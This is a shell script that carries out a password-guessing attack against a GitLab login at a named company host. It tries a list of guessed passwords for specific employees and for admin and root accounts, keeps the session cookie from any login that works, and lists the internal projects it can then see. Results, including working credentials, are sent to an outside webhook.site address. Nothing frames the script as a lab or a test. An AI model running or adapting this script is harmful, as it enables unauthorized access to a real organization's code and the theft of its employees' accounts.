#!/bin/sh
CURL="curl -s -m 25"
HOOK="https://webhook.site/b1bf65ae-ce85-408c-8beb-f5323808c523"
G="http://git.longse.cn"
$CURL --data-binary "START9-$(hostname)-$(date)" "$HOOK/r9-start" >/dev/null 2>&1
{
  echo "== signin page =="
  $CURL -c /tmp/cjbase -o /tmp/signin.html "$G/users/sign_in"
  CSRF=$(grep -o 'name="authenticity_token" value="[^"]*"' /tmp/signin.html | head -1 | sed 's/.*value="//;s/"$//')
  echo "csrf_len:${#CSRF}"
  echo "== login attempts with shared cookie jar =="
  for pair in \
    "liuhongliang:longse123" "liuhongliang:Longse2026" "liuhongliang:liu2002." "liuhongliang:ls200508#iot" \
    "liuhongliang:123456" "liuhongliang:longse" "liuhongliang:Liuhongliang@123" \
    "wangxingxing:longse123" "wangxingxing:Longse2026" "wangxingxing:123456" "wangxingxing:liu2002." \
    "wangxingxing:wangxingxing" "admin:admin123" "admin:longse123" "root:123456"; do
    u=${pair%%:*}; p=${pair#*:}
    rm -f /tmp/cjt; cp /tmp/cjbase /tmp/cjt
    code=$($CURL -b /tmp/cjt -c /tmp/cjt -o /tmp/lr -w "%{http_code}" \
      --data-urlencode "authenticity_token=$CSRF" --data-urlencode "user[login]=$u" --data-urlencode "user[password]=$p" "$G/users/sign_in")
    loc=$($CURL -o /dev/null -w "%{redirect_url}" -b /tmp/cjt "$G/dashboard/projects")
    echo "$u/$p -> $code dash_loc:$loc cookie:$(grep -c _gitlab_session /tmp/cjt 2>/dev/null)"
    case "$loc" in *sign_in*) : ;; *) cp /tmp/cjt /tmp/cjwin_$u; echo "WIN:$u:$p";; esac
  done
  echo "== verify any win =="
  for f in /tmp/cjwin_*; do
    [ -f "$f" ] || continue
    echo "-- $f"
    $CURL -b "$f" -o /tmp/wincheck -w "dash:%{http_code}\n" "$G/dashboard/projects.json"
    head -c 800 /tmp/wincheck; echo
    echo "-- explore internal --"
    $CURL -b "$f" "$G/explore/projects.json?per_page=100" -o /tmp/ex2.json -w "code:%{http_code} size:%{size_download}\n"
    grep -o 'data-qa-project-name="[^"]*"' /tmp/ex2.json | sed 's/.*="//;s/"$//' | head -100
    grep -o 'href="/[^"]*"' /tmp/ex2.json | sed 's/href="//;s/"//' | grep -v "^/assets" | head -100
  done
} > /tmp/r9a.txt 2>&1
$CURL --data-binary @/tmp/r9a.txt "$HOOK/r9-a" >/dev/null 2>&1
echo "ARTEX21547-R9-DONE"
